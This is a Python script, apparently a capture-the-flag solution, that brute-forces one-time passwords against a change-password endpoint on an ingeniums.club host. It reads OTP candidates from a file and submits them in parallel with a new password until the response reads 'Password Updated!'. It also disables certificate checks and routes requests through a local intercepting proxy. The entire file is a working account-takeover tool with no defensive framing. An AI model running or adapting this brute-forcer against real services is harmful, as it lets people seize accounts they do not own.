import requests
import multiprocessing
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
# Target URL
url = "https://budapest.web.ingeniums.club/change-password"

# Headers
headers = {
    "Host": "budapest.web.ingeniums.club",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "https://budapest.web.ingeniums.club",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-User": "?1",
    "Priority": "u=0, i",
    "Te": "trailers",
    "Connection": "keep-alive",
}

# New password to set
new_password = "testt"  # Replace with the desired password

# File containing OTPs (one per line)
otp_file = "otps.txt"

# Function to test a single OTP
def test_otp(otp):
    # Prepare the payload
    payload = {
        "password": new_password,
        "otp": otp.strip(),  # Remove any leading/trailing whitespace
    }

    # Send the POST request
    try:
        response = requests.post(url, headers=headers,proxies=proxies , data=payload, verify=False)

        # Check if the OTP was accepted
        if response.status_code == 200 and "Password Updated!" in response.text:
            print(f"OTP {otp.strip()} accepted! Password changed successfully.")
            return True, otp.strip()
        else:
            print(f"OTP {otp.strip()} rejected. Status code: {response.status_code}")
            return False, otp.strip()
    except Exception as e:
        print(f"OTP {otp.strip()} failed: {e}")
        return False, otp.strip()

# Function to process OTPs in parallel
def brute_force_otps(otp_list):
    with multiprocessing.Pool(processes=multiprocessing.cpu_count()) as pool:
        results = pool.map(test_otp, otp_list)
        for success, otp in results:
            if success:
                print(f"Success! Valid OTP: {otp}")
                pool.terminate()  # Stop all processes if a valid OTP is found
                break

# Read OTPs from the file and test them
def main():
    with open(otp_file, "r") as file:
        otp_list = file.readlines()
        brute_force_otps(otp_list)

# Run the brute-force
if __name__ == "__main__":
    main()